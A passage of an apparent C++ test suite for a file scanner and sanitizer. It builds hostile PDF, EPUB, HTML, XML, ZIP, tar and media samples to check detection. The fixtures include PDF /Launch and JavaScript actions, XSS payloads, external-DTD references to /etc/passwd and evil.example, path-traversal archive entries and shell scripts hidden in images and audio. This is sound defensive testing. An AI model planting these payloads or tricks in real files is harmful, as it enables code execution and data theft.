    ogg.insert(ogg.end(), {'O', 'g', 'g', 'S', 0x00, 0x00});
    ogg.insert(ogg.end(), 20, 0);
    ogg.push_back(0x01);
    ogg.push_back(255);
    ogg.insert(ogg.end(), p1_payload.begin(), p1_payload.end());
    // Page 1: continuation flag 0x01
    ogg.insert(ogg.end(), {'O', 'g', 'g', 'S', 0x00, 0x01});
    ogg.insert(ogg.end(), 20, 0);
    ogg.push_back(0x01);
    ogg.push_back(static_cast<uint8_t>(p2_payload.size()));
    ogg.insert(ogg.end(), p2_payload.begin(), p2_payload.end());
    auto r_ogg = scan_file(env.write_file("multipage_tags.ogg", ogg));
    CHECK_EQ(r_ogg.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_ogg).count("OGG_METADATA_SCRIPT") == 1);

    // 5. JsonValue::as_int() out-of-range double MUST NOT trigger UB
    JsonValue huge = JsonValue::parse("1e30");
    CHECK_EQ(huge.as_int(42), 42);
    JsonValue neg_huge = JsonValue::parse("-1e30");
    CHECK_EQ(neg_huge.as_int(7), 7);

    // 6. sanitize_file refuses in-place overwrite via hardlink (fs::equivalent)
    std::string hlink = (env.root / "app0_exec_hardlink.jpg").string();
    fs::create_hard_link(p_jpg, hlink);
    auto eq_res = sanitize_file(p_jpg, hlink);
    CHECK(!eq_res.success);
}

void test_pdf_r7_objstm_overlap_oom_unclosed_parens_eof_in_obj_and_endstream_deadzone() {
    TempEnv env;
    // 1. Overlapping /ObjStm pairs MUST NOT blow RAM/CPU and MUST detect /Launch
    std::string idx_part;
    for (int k = 0; k < 500; ++k) {
        idx_part += std::to_string(10 + k) + " 0 ";
    }
    std::string body_part = "<</S /Launch /F (evil.sh)>>" + std::string(1024, ' ');
    std::string objstm_raw = idx_part + body_part;
    ByteVec objstm_z = zlib_compress_bytes(objstm_raw);
    std::string pdf1 =
        "%PDF-1.7\n1 0 obj\n<< /Type%comment\n/ObjStm /N 500 /First " + std::to_string(idx_part.size()) +
        " /Filter /FlateDecode /Length " + std::to_string(objstm_z.size()) + " >>\nstream\n" +
        bytes_to_string(objstm_z) + "\nendstream\nendobj\n%%EOF\n";
    auto r1 = scan_file(env.write_str("overlap_objstm.pdf", pdf1));
    CHECK_EQ(r1.verdict, Verdict::RED);
    CHECK(finding_codes(r1).count("PDF_LAUNCH") == 1);

    // 2. 50,000 unclosed '(' inside obj 1 + obj 2 malicious JS MUST finish fast (O(N)) and catch RED
    std::string pdf2 =
        "%PDF-1.7\n1 0 obj\n<< /Note " + std::string(50000, '(') + " >>\nendobj\n"
        "2 0 obj\n<< /S /JavaScript";
    pdf2.push_back('\0'); // ISO 32000-1 NUL whitespace
    pdf2 += "/JS (app.alert(1)) >>\nendobj\n%%EOF\n";
    auto r2 = scan_file(env.write_file("unclosed_parens.pdf", ascii_to_bytes(pdf2)));
    CHECK_EQ(r2.verdict, Verdict::RED);
    CHECK(finding_codes(r2).count("PDF_JAVASCRIPT") == 1);

    // 3. %%EOF comment inside object dict MUST NOT truncate object
    std::string pdf3 =
        "%PDF-1.7\n1 0 obj\n<<\n%%EOF\n/S /Launch /F (evil.sh) >>\nendobj\n%%EOF\n";
    auto r3 = scan_file(env.write_str("eof_in_obj.pdf", pdf3));
    CHECK_EQ(r3.verdict, Verdict::RED);
    CHECK(finding_codes(r3).count("PDF_LAUNCH") == 1);

    // 4. Literal "endstream (" inside stream data MUST NOT swallow subsequent obj 2 into a dead zone
    std::string stream_body = "hello endstream ( fake open paren";
    std::string pdf4 =
        "%PDF-1.7\n1 0 obj\n<< /Length " + std::to_string(stream_body.size()) + " >>\n"
        "stream\n" + stream_body + "\nendstream\nendobj\n"
        "2 0 obj\n<< /S /Launch /F (evil.sh) >>\nendobj\n%%EOF\n";
    auto r4 = scan_file(env.write_str("endstream_paren.pdf", pdf4));
    CHECK_EQ(r4.verdict, Verdict::RED);
    CHECK(finding_codes(r4).count("PDF_LAUNCH") == 1);
}

void test_tar_r7_xz_trailing_exec_conttype_pax_clear_and_nested_gz_exec() {
    TempEnv env;
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");

#ifdef WARDEN_HAS_LZMA
    // 1. Valid .tar.xz + appended executable after XZ footer -> MUST be RED (TAR_TRAILING_EXEC)
    {
        ByteVec tar;
        append_tar_entry(tar, "clean.txt", '0', ascii_to_bytes("hello\n"));
        finish_tar(tar);
        size_t out_cap = tar.size() + 4096;
        ByteVec xz(out_cap);
        size_t out_pos = 0;
        lzma_ret lrc = lzma_easy_buffer_encode(
            1, LZMA_CHECK_CRC64, nullptr, tar.data(), tar.size(), xz.data(), &out_pos, xz.size());
        CHECK(lrc == LZMA_OK);
        xz.resize(out_pos);
        xz.insert(xz.end(), sh.begin(), sh.end());
        auto r_xz = scan_file(env.write_file("poly.tar.xz", xz));
        CHECK_EQ(r_xz.verdict, Verdict::RED);
        CHECK(finding_codes(r_xz).count("TAR_TRAILING_EXEC") == 1);
    }
#endif

    // 2. TAR POSIX typeflag '7' (CONTTYPE) containing shell script disguised as .txt -> RED
    {
        ByteVec tar;
        append_tar_entry(tar, "notes.txt", '7', sh);
        finish_tar(tar);
        auto r = scan_file(env.write_file("conttype.tar", tar));
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("TAR_DISGUISED_EXECUTABLE") == 1);
    }

    // 3. Global PAX 'g' path=benign.txt + per-file PAX 'x' path= (empty clear) + ustar ../../evil.sh
    {
        ByteVec tar;
        append_tar_entry(tar, "pax_g", 'g', ascii_to_bytes("19 path=benign.txt\n"));
        append_tar_entry(tar, "pax_x", 'x', ascii_to_bytes("8 path=\n"));
        append_tar_entry(tar, "../../evil.sh", '0', ascii_to_bytes("echo hi\n"));
        finish_tar(tar);
        auto r = scan_file(env.write_file("pax_clear.tar", tar));
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("TAR_SLIP_PATH_TRAVERSAL") == 1);
    }

    // 4. Nested single-file .gz executable inside a ZIP archive -> RED (COMPRESSED_EXECUTABLE)
    {
        ByteVec gz_exec = gzip_compress_bytes(sh);
        ZipWriter zw;
        zw.add_entry("blob.bin.gz", gz_exec);
        std::string zp = (env.root / "nested_gz.zip").string();
        zw.finish_to_file(zp);
        auto r = scan_file(zp);
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("COMPRESSED_EXECUTABLE") == 1);
    }
}

void test_zip_r7_fake_eocd_in_comment_dir_nul_symlink_nul_and_nested_tail() {
    TempEnv env;
    // 1. Valid ZIP with >512 fake PK\x05\x06 markers inside real EOCD comment -> exact-EOF finds real ZIP
    {
        ZipWriter zw;
        zw.add_entry("bad.svg", R"(<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>)");
        ByteVec zbytes = zw.finish_to_buffer();
        // Append 600 copies of PK\x05\x06 (2400 bytes) as the real EOCD comment (update comment_len at end-2)
        uint16_t extra_comment = 600 * 4;
        zbytes[zbytes.size() - 2] = static_cast<uint8_t>(extra_comment & 0xFF);
        zbytes[zbytes.size() - 1] = static_cast<uint8_t>((extra_comment >> 8) & 0xFF);
        for (int k = 0; k < 600; ++k) {
            zbytes.insert(zbytes.end(), {'P', 'K', 0x05, 0x06});
        }
        auto r = scan_file(env.write_file("many_fake_eocds.zip", zbytes));
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("EPUB_SCRIPT_TAG") == 1);
    }

    // 2. ZIP entry with trailing '/' + NUL byte ("../../evil.sh\0/") MUST NOT bypass via is_directory()
    {
        ZipWriter zw;
        std::string nul_dir("../../evil.sh\0/", 15);
        zw.add_entry(nul_dir, "echo hi\n", ZipWriter::kStored);
        std::string zp = (env.root / "dir_nul.zip").string();
        zw.finish_to_file(zp);
        auto r = scan_file(zp);
        CHECK_EQ(r.verdict, Verdict::RED);
        auto codes = finding_codes(r);
        CHECK(codes.count("ZIP_SLIP_PATH_TRAVERSAL") == 1);
        CHECK(codes.count("ZIP_NUL_BYTE_FILENAME") == 1);
    }

    // 3. ZIP symlink with NUL-truncated target ("..\0/safe") -> RED (ZIP_DANGEROUS_SYMLINK)
    {
        ZipWriter zw;
        std::string target("..\0/safe", 8);
        zw.add_entry("lnk", target, ZipWriter::kStored);
        ByteVec zb = zw.finish_to_buffer();
        const uint8_t cd_sig[4] = {'P', 'K', 0x01, 0x02};
        size_t cd_pos = find_bytes(zb.data(), zb.size(), cd_sig, 4);
        CHECK(cd_pos != std::string::npos);
        // Set version_made_by = UNIX (3 << 8) and external_attrs = S_IFLNK (0120777 << 16)
        zb[cd_pos + 4] = 20;
        zb[cd_pos + 5] = 3;
        uint32_t ext_attrs = 0120777u << 16;
        zb[cd_pos + 38] = static_cast<uint8_t>(ext_attrs & 0xFF);
        zb[cd_pos + 39] = static_cast<uint8_t>((ext_attrs >> 8) & 0xFF);
        zb[cd_pos + 40] = static_cast<uint8_t>((ext_attrs >> 16) & 0xFF);
        zb[cd_pos + 41] = static_cast<uint8_t>((ext_attrs >> 24) & 0xFF);
        auto r = scan_file(env.write_file("sym_nul.zip", zb));
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("ZIP_DANGEROUS_SYMLINK") == 1);
    }

    // 4. Nested ZIP with executable appended after inner EOCD -> RED (ZIP_TRAILING_EXEC)
    {
        ZipWriter inner;
        inner.add_entry("ok.txt", "clean\n");
        ByteVec inner_bytes = inner.finish_to_buffer();
        ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");
        inner_bytes.insert(inner_bytes.end(), sh.begin(), sh.end());
        ZipWriter outer;
        outer.add_entry("sub.zip", inner_bytes);
        std::string zp = (env.root / "outer_nested_tail.zip").string();
        outer.finish_to_file(zp);
        auto r = scan_file(zp);
        CHECK_EQ(r.verdict, Verdict::RED);
        CHECK(finding_codes(r).count("ZIP_TRAILING_EXEC") == 1);
    }
}

void test_markup_r7_bogus_pi_cdata_nested_lt_stray_quote_css_entities_and_public_dtd() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<?xml ><script>alert(1)</script>?>)HTML"
                 R"HTML(<![CDATA[><img src="x" onerror="alert(2)"/>]]>)HTML"
                 R"HTML(<!DOCTYPE foo PUBLIC "-//x" "/etc/passwd">)HTML"
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><head>)HTML"
                 "<style>body { background: url(/*c*/\n\"\\6a avascript:alert(7)\"); }</style>"
                 R"HTML(</head><body>)HTML"
                 R"HTML(<img src=x a=< onerror=alert(3)>)HTML"
                 R"HTML(<script a=< >alert(4)</script>)HTML"
                 R"HTML(<div ' > <iframe src="javascript:alert(5)" > '>)HTML"
                 R"HTML(<a href="data:text&sol;html,&lt;script&gt;alert(6)&lt;/script&gt;">d</a>)HTML"
                 R"HTML(<img srcset="local.png 1x&#44; &#x68;ttps://evil.example/px.png 2x" alt="t"/>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string ep = (env.root / "r7_markup.epub").string();
    zw.finish_to_file(ep);

    auto before = scan_file(ep);
    CHECK_EQ(before.verdict, Verdict::RED);
    auto cb = finding_codes(before);
    CHECK(cb.count("EPUB_EXTERNAL_DOCTYPE") == 1);
    CHECK(cb.count("EPUB_DATA_URI_ACTIVE") == 1);
    CHECK(cb.count("EPUB_JAVASCRIPT_URI") == 1);

    auto res = sanitize_file(ep);
    CHECK(res.success);
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
    auto zf = ZipArchive::open_file(*res.output_path);
    CHECK(zf.has_value());
    std::string ch1;
    for (size_t i = 0; i < zf->entries().size(); ++i) {
        if (zf->entries()[i].filename == "OEBPS/ch1.xhtml") {
            ch1 = bytes_to_string(zf->read_entry(i).data);
        }
    }
    CHECK(ch1.find("<script") == std::string::npos);
    CHECK(ch1.find("onerror") == std::string::npos);
    CHECK(ch1.find("<iframe") == std::string::npos);
    CHECK(ch1.find("evil.example") == std::string::npos);
    CHECK(ch1.find("DOCTYPE") == std::string::npos);
}

void test_magic_r7_utf16_nonascii_gif_html_polyglot_app_slash_and_media_gaps() {
    TempEnv env;
    // 1. UTF-16LE HTML with non-ASCII CJK prefix MUST NOT misdetect as MP3; MUST detect <script>
    ByteVec u16 = {0xFF, 0xFE, 0x20, 0x00};
    for (int k = 0; k < 20; ++k) {
        u16.push_back(0x2D);
        u16.push_back(0x4E); // U+4E2D ('中')
    }
    std::string tail_js = "<script>alert(1)</script>";
    for (char c : tail_js) {
        u16.push_back(static_cast<uint8_t>(c));
        u16.push_back(0x00);
    }
    CHECK(detect_magic(u16) != "MP3");
    auto r_u16 = scan_file(env.write_file("cjk_utf16.html", u16));
    CHECK_EQ(r_u16.verdict, Verdict::RED);
    CHECK(finding_codes(r_u16).count("MARKUP_SCRIPT_TAG") == 1);

    // 2. GIF89a + <script> saved as .html -> detects MARKUP_SCRIPT_TAG + EXTENSION_MISMATCH
    const char raw_gif_html[] = "GIF89a\x01\x00\x01\x00\x00\x00\x00\x3b<script>alert(1)</script>";
    ByteVec gif_html(reinterpret_cast<const uint8_t*>(raw_gif_html),
                     reinterpret_cast<const uint8_t*>(raw_gif_html) + sizeof(raw_gif_html) - 1);
    auto r_gh = scan_file(env.write_file("poly.html", gif_html));
    CHECK_EQ(r_gh.verdict, Verdict::RED);
    auto cgh = finding_codes(r_gh);
    CHECK(cgh.count("MARKUP_SCRIPT_TAG") == 1);
    CHECK(cgh.count("EXTENSION_MISMATCH") == 1);

    // 3. Trailing slash on .app/ bundle in collect_targets MUST descend into Contents/MacOS
    fs::create_directories(env.root / "Demo.app" / "Contents" / "MacOS");
    env.write_str("Demo.app/Contents/MacOS/run", "#!/bin/sh\necho hi\n");
    auto [targets, errs] = collect_targets({(env.root / "Demo.app").string() + "/"}, false, false);
    CHECK(errs.empty());
    CHECK_EQ(targets.size(), size_t(1));

    // 4. PNG with non-empty IEND smuggling shell script -> RED, sanitized -> GREEN
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, static_cast<uint8_t>(sh.size()), 'I', 'E', 'N', 'D'};
    png.insert(png.end(), sh.begin(), sh.end());
    png.insert(png.end(), {0, 0, 0, 0});
    std::string p_png = env.write_file("bad_iend.png", png);
    auto r_png = scan_file(p_png);
    CHECK_EQ(r_png.verdict, Verdict::RED);
    CHECK(finding_codes(r_png).count("PNG_CUSTOM_CHUNK_EXEC") == 1);
    auto s_png = sanitize_file(p_png);
    CHECK(s_png.success);
    CHECK_EQ(s_png.after_report->verdict, Verdict::GREEN);

    // 5. JPEG with inter-segment executable data (after valid JFIF APP0, before EOI) -> RED
    ByteVec jpg = {0xFF, 0xD8,
                   0xFF, 0xE0, 0x00, 0x10,
                   'J', 'F', 'I', 'F', 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00};
    jpg.insert(jpg.end(), sh.begin(), sh.end());
    jpg.push_back(0xFF);
    jpg.push_back(0xD9);
    auto r_jpg = scan_file(env.write_file("interseg.jpg", jpg));
    CHECK_EQ(r_jpg.verdict, Verdict::RED);
    CHECK(finding_codes(r_jpg).count("JPEG_METADATA_EXEC") == 1);

    // 6. sanitize_terminal_string strips Unicode Bidi RLO (U+202E)
    std::string rlo_str = std::string("a\xE2\x80\xAE" "fdp.exe");
    std::string safe_term = sanitize_terminal_string(rlo_str);
    CHECK(safe_term.find("\xE2\x80\xAE") == std::string::npos);
}

void test_pdf_r8_cross_obj_unclosed_paren_openaction_spoof_comment_obf_and_hex_uri() {
    TempEnv env;

    // 1. Unclosed '(' in obj 1 + malicious /Launch in obj 2 + stray ')' in later comment -> MUST still detect PDF_LAUNCH
    std::string pdf1 =
        "%PDF-1.7\n"
        "1 0 obj << /Note (unclosed string >> endobj\n"
        "2 0 obj << /S /Launch /F (evil.sh) >> endobj\n"
        "% stray closing paren )\n"
        "%%EOF\n";
    auto r1 = scan_file(env.write_str("cross_obj_paren.pdf", pdf1));
    CHECK_EQ(r1.verdict, Verdict::RED);
    CHECK(finding_codes(r1).count("PDF_LAUNCH") == 1);

    // 2. Unclosed '(' in obj 1 WITHOUT endobj + malicious /Launch in obj 2 + stray ')' later -> MUST detect PDF_LAUNCH
    std::string pdf2 =
        "%PDF-1.7\n"
        "1 0 obj << /Note (unclosed >>\n"
        "2 0 obj << /S /Launch /F (evil.sh) >> endobj\n"
        "3 0 obj << /X ()) >> endobj\n"
        "%%EOF\n";
    auto r2 = scan_file(env.write_str("cross_obj_no_endobj.pdf", pdf2));
    CHECK_EQ(r2.verdict, Verdict::RED);
    CHECK(finding_codes(r2).count("PDF_LAUNCH") == 1);

    // 3. Inline /OpenAction with '(>>)' inside literal string hiding /Next /Named -> RED PDF_OPENACTION_ACTIVE
    std::string pdf3 =
        "%PDF-1.7\n"
        "1 0 obj << /Type /Catalog /OpenAction << /S /GoTo /D (>>) /Next << /S /Named /N /Print >> >> >> endobj\n"
        "%%EOF\n";
    auto r3 = scan_file(env.write_str("openaction_gtgt.pdf", pdf3));
    CHECK_EQ(r3.verdict, Verdict::RED);
    CHECK(finding_codes(r3).count("PDF_OPENACTION_ACTIVE") == 1);

    // 4. Decoy /OpenAction inside /Title literal string before real active /OpenAction -> RED PDF_OPENACTION_ACTIVE
    std::string pdf4 =
        "%PDF-1.7\n"
        "1 0 obj << /Title (/OpenAction 99 0 R) /OpenAction << /S /Named /N /Print >> >> endobj\n"
        "99 0 obj << /S /GoTo /D [0 /Fit] >> endobj\n"
        "%%EOF\n";
    auto r4 = scan_file(env.write_str("openaction_spoof.pdf", pdf4));
    CHECK_EQ(r4.verdict, Verdict::RED);
    CHECK(finding_codes(r4).count("PDF_OPENACTION_ACTIVE") == 1);

    // 5. Comment containing '(' before hex-obfuscated /Java#53cript + comment ')' -> RED PDF_HEX_OBFUSCATED_KEYWORD
    std::string pdf5 =
        "%PDF-1.7\n"
        "1 0 obj <<\n% (\n/Java#53cript /Launch\n% )\n>> endobj\n"
        "%%EOF\n";
    auto r5 = scan_file(env.write_str("comment_paren_obf.pdf", pdf5));
    CHECK_EQ(r5.verdict, Verdict::RED);
    CHECK(finding_codes(r5).count("PDF_HEX_OBFUSCATED_KEYWORD") == 1);

    // 6. Whitespace-padded (>8192 spaces) hex /URI <...javascript:alert(1)...> -> WARN PDF_JS_URI_LINKS
    std::string pdf6 =
        "%PDF-1.7\n"
        "1 0 obj << /S /URI /URI <" + std::string(9000, ' ') + "6a6176617363726970743a616c657274283129> >> endobj\n"
        "%%EOF\n";
    auto r6 = scan_file(env.write_str("padded_hex_uri.pdf", pdf6));
    CHECK_EQ(r6.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r6).count("PDF_JS_URI_LINKS") == 1);
}

void test_markup_r8_tab_uri_closing_tag_attrs_srcset_data_comma_and_long_xml_comment() {
    TempEnv env;

    // 1. Literal ASCII tab/newline inside javascript:/data: URI schemes in HTML -> RED
    std::string tab_html =
        "<html><body><a href=\"java\tscript:alert(1)\">click</a>"
        "<a href=\"da\nta:text/html,hi\">d</a>"
        "<meta http-equiv=\" refresh\" content=\"0;url=https://evil.example\"></body></html>";
    auto r_tab = scan_file(env.write_str("tab_uri.html", tab_html));
    CHECK_EQ(r_tab.verdict, Verdict::RED);
    auto ctab = finding_codes(r_tab);
    CHECK(ctab.count("MARKUP_JAVASCRIPT_URI") == 1);
    CHECK(ctab.count("MARKUP_DATA_URI_ACTIVE") == 1);
    CHECK(ctab.count("MARKUP_META_REFRESH") == 1);

    // 2. CDR strips attributes on closing tags, handles </style x>, and drops entire comma-containing data: srcset candidate
    std::string dirty_html =
        "<html><body><div>ok</div onclick=\"alert(1)\">"
        "<style>p{color:red}</style x><script>alert(1)</script>"
        "<source srcset=\"data:image/svg+xml,<svg onload=alert(1)> 1x, local.png 2x\"/>"
        "</body></html>";
    std::string p_dirty = env.write_str("dirty_r8.html", dirty_html);
    auto r_before = scan_file(p_dirty);
    CHECK_EQ(r_before.verdict, Verdict::RED);
    auto s_res = sanitize_file(p_dirty);
    CHECK(s_res.success);
    CHECK(s_res.after_report.has_value());
    CHECK_EQ(s_res.after_report->verdict, Verdict::GREEN);
    ByteVec cleaned_bytes = read_file_bytes(*s_res.output_path);
    std::string cleaned_str = bytes_to_string(cleaned_bytes);
    CHECK(cleaned_str.find("onclick") == std::string::npos);
    CHECK(cleaned_str.find("onload") == std::string::npos);
    CHECK(cleaned_str.find("local.png 2x") != std::string::npos);

    // 3. Standalone .xml with >1024-byte leading comment before external DOCTYPE -> RED, CDR -> GREEN
    std::string long_xml = "<!-- " + std::string(1500, 'A') + " -->\n"
                           "<!DOCTYPE r SYSTEM \"http://evil.example/x.dtd\">\n<r>ok</r>\n";
    std::string p_xml = env.write_str("long_comment.xml", long_xml);
    auto r_xml = scan_file(p_xml);
    CHECK_EQ(r_xml.verdict, Verdict::RED);
    CHECK(finding_codes(r_xml).count("MARKUP_EXTERNAL_DOCTYPE") == 1);
    auto s_xml = sanitize_file(p_xml);
    CHECK(s_xml.success);
    CHECK_EQ(s_xml.after_report->verdict, Verdict::GREEN);
}

void test_zip_tar_r8_crc_mismatch_still_scans_double_gz_fake_concat_and_ustar_override() {
    TempEnv env;

    // 1. EPUB with intentionally corrupted non-zero CRC-32 on <script> chapter -> MUST still detect EPUB_SCRIPT_TAG + ZIP_CRC_MISMATCH
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("ch1.xhtml", "<html><script>alert(1)</script></html>");
    ByteVec epub_bytes = zw.finish_to_buffer();
    static const uint8_t kCdSig[4] = {0x50, 0x4B, 0x01, 0x02};
    size_t cd1 = find_bytes(epub_bytes.data(), epub_bytes.size(), kCdSig, 4);
    size_t cd2 = find_bytes(epub_bytes.data(), epub_bytes.size(), kCdSig, 4, cd1 + 4);
    CHECK(cd2 != std::string::npos);
    // Corrupt CRC-32 in CD entry for ch1.xhtml (offset +16)
    epub_bytes[cd2 + 16] ^= 0xFF;
    auto r_crc = scan_file(env.write_file("bad_crc.epub", epub_bytes));
    CHECK_EQ(r_crc.verdict, Verdict::RED);
    auto ccrc = finding_codes(r_crc);
    CHECK(ccrc.count("EPUB_SCRIPT_TAG") == 1);
    CHECK(ccrc.count("ZIP_CRC_MISMATCH") == 1);

    // 2. Prepended-stub ZIP with decoy PK\x01\x02 at unshifted cd_offset -> shifted CD still parsed & ELF caught
    ZipWriter zw2;
    ByteVec elf = {0x7F, 'E', 'L', 'F', 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0};
    zw2.add_entry("readme.txt", elf);
    ByteVec inner_zip = zw2.finish_to_buffer();
    size_t inner_cd_off = find_bytes(inner_zip.data(), inner_zip.size(), kCdSig, 4);
    CHECK(inner_cd_off != std::string::npos);
    ByteVec stub(inner_cd_off + 64, 'P');
    // Plant decoy PK\x01\x02 at unshifted inner_cd_off inside the prepended stub
    stub[inner_cd_off + 0] = 0x50;
    stub[inner_cd_off + 1] = 0x4B;
    stub[inner_cd_off + 2] = 0x01;
    stub[inner_cd_off + 3] = 0x02;
    stub.insert(stub.end(), inner_zip.begin(), inner_zip.end());
    FileReport nested_rep;
    nested_rep.size = stub.size();
    analyze_zip_bytes(stub, "stub.zip", nested_rep, false, 0);
    nested_rep.finalize();
    CHECK_EQ(nested_rep.verdict, Verdict::RED);
    CHECK(finding_codes(nested_rep).count("ZIP_DISGUISED_EXECUTABLE") == 1);

    // 3. Double-gzipped shell script (gzip(gzip("#!/bin/sh\nid\n"))) -> RED COMPRESSED_EXECUTABLE
    ByteVec gz1 = gzip_compress_bytes(ascii_to_bytes("#!/bin/sh\nid\n"));
    ByteVec gz2 = gzip_compress_bytes(gz1);
    auto r_dgz = scan_file(env.write_file("double.sh.gz", gz2));
    CHECK_EQ(r_dgz.verdict, Verdict::RED);
    CHECK(finding_codes(r_dgz).count("COMPRESSED_EXECUTABLE") == 1);

    // 4. Single-file gzip shell script + fake trailing 0x1F 0x8B garbage (and corrupted-CRC trailer) -> MUST stay RED
    ByteVec gz_bad_tail = gz1;
    gz_bad_tail.push_back(0x1F);
    gz_bad_tail.push_back(0x8B);
    gz_bad_tail.push_back(0x00);
    gz_bad_tail.push_back(0xFF);
    auto r_gbt = scan_file(env.write_file("exec_bad_concat.gz", gz_bad_tail));
    CHECK_EQ(r_gbt.verdict, Verdict::RED);
    CHECK(finding_codes(r_gbt).count("COMPRESSED_EXECUTABLE") == 1);

    ByteVec gz_bad_crc = gz1;
    gz_bad_crc.back() ^= 0xFF;
    auto r_gbc = scan_file(env.write_file("exec_bad_crc.gz", gz_bad_crc));
    CHECK_EQ(r_gbc.verdict, Verdict::RED);
    CHECK(finding_codes(r_gbc).count("COMPRESSED_EXECUTABLE") == 1);

    // 5. Clean tar.gz + fake trailing 0x1F 0x8B + #!/bin/sh -> RED TAR_TRAILING_EXEC
    ByteVec clean_tar;
    append_tar_entry(clean_tar, "hello.txt", '0', ascii_to_bytes("hi"));
    finish_tar(clean_tar);
    ByteVec tgz_fake = gzip_compress_bytes(clean_tar);
    ByteVec fake_sh = {0x1F, 0x8B, '#', '!', '/', 'b', 'i', 'n', '/', 's', 'h', '\n', 'i', 'd', '\n'};
    tgz_fake.insert(tgz_fake.end(), fake_sh.begin(), fake_sh.end());
    auto r_tf = scan_file(env.write_file("fake_concat.tar.gz", tgz_fake));
    CHECK_EQ(r_tf.verdict, Verdict::RED);
    CHECK(finding_codes(r_tf).count("TAR_TRAILING_EXEC") == 1);

    // 6. TAR where raw ustar header name has traversal "../../../etc/pwn" overridden by GNU 'L' "safe.txt" -> RED
    ByteVec tar_override;
    ByteVec lname = ascii_to_bytes("safe.txt");
    lname.push_back(0);
    append_tar_entry(tar_override, "././@LongLink", 'L', lname);
    append_tar_entry(tar_override, "../../../etc/pwn", '0', ascii_to_bytes("data"));
    finish_tar(tar_override);
    auto r_tov = scan_file(env.write_file("ustar_override.tar", tar_override));
    CHECK_EQ(r_tov.verdict, Verdict::RED);
    CHECK(finding_codes(r_tov).count("TAR_SLIP_PATH_TRAVERSAL") == 1);
}

void test_media_and_core_r8_flac_tail_mkv_unknown_seg_double_dot_ext_and_vt_future_cache() {
    TempEnv env;

    // 1. FLAC with appended shell script -> RED FLAC_TRAILING_EXEC
    ByteVec flac = {'f', 'L', 'a', 'C',
                    0x80, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0x00, // last STREAMINFO block (4B)
                    0xFF, 0xF8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");
    flac.insert(flac.end(), sh.begin(), sh.end());
    auto r_flac = scan_file(env.write_file("tail.flac", flac));
    CHECK_EQ(r_flac.verdict, Verdict::RED);
    CHECK(finding_codes(r_flac).count("FLAC_TRAILING_EXEC") == 1);

    // 2. MKV with unknown-size Segment (0x01FFFFFFFFFFFFFF) + trailing shell script -> RED MKV_TRAILING_EXEC
    ByteVec mkv = {
        0x1A, 0x45, 0xDF, 0xA3, 0x8C, // EBML header (12 bytes)
        0x42, 0x82, 0x88, 'm', 'a', 't', 'r', 'o', 's', 'k', 'a', 0x00,
        0x18, 0x53, 0x80, 0x67, 0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Segment unknown size
        0xEC, 0x82, 0x00, 0x00, // Void child (2 bytes)
        0x00 // invalid EBML VINT 0x00 stops child walker before trailing exec
    };
    mkv.insert(mkv.end(), sh.begin(), sh.end());
    auto r_mkv = scan_file(env.write_file("unknown_seg.mkv", mkv));
    CHECK_EQ(r_mkv.verdict, Verdict::RED);
    CHECK(finding_codes(r_mkv).count("MKV_TRAILING_EXEC") == 1);

    // 3. Double-dot double-extension disguise ("invoice.pdf..command") -> RED FILENAME_DOUBLE_EXT_EXEC
    auto r_dd = scan_file(env.write_str("invoice.pdf..command", "echo hi\n"));
    CHECK_EQ(r_dd.verdict, Verdict::RED);
    CHECK(finding_codes(r_dd).count("FILENAME_DOUBLE_EXT_EXEC") == 1);

    // 4. vt_cache_get rejects poisoned far-future cached_at timestamps
    std::string h = sha256_hex_bytes(sh.data(), sh.size());
    vt_cache_put(h, 200, JsonValue::object(), /*now=*/1000000.0);
    auto future_hit = vt_cache_get(h, 3600.0, /*now=*/1000.0);
    CHECK(!future_hit.has_value());
}

void test_r9_pdf_nondict_paren_xz_excess_zeros_and_srcset_tab_desc() {
    TempEnv env;

    // 1. Non-dict obj 1 with unclosed '(' and missing endobj, followed by obj 2 with /Launch and stray ')' before endobj -> RED
    std::string pdf =
        "%PDF-1.7\n"
        "1 0 obj (unclosed\n"
        "2 0 obj << /S /Launch /F (evil.sh) /Note ) >> endobj\n"
        "%%EOF\n";
    auto r_pdf = scan_file(env.write_str("nondict_unclosed.pdf", pdf));
    CHECK_EQ(r_pdf.verdict, Verdict::RED);
    CHECK(finding_codes(r_pdf).count("PDF_LAUNCH") == 1);

    // 2. CDR strips literal-tab java\tscript: and malicious descriptors inside srcset -> GREEN
    std::string html =
        "<html><body>"
        "<source srcset=\"java\tscript:alert(1) 1x, local.png (javascript:alert(1)), ok.png 2x\"/>"
        "</body></html>";
    std::string p_html = env.write_str("srcset_r9.html", html);
    CHECK_EQ(scan_file(p_html).verdict, Verdict::RED);
    auto s_html = sanitize_file(p_html);
    CHECK(s_html.success);
    CHECK(s_html.after_report.has_value());
    CHECK_EQ(s_html.after_report->verdict, Verdict::GREEN);
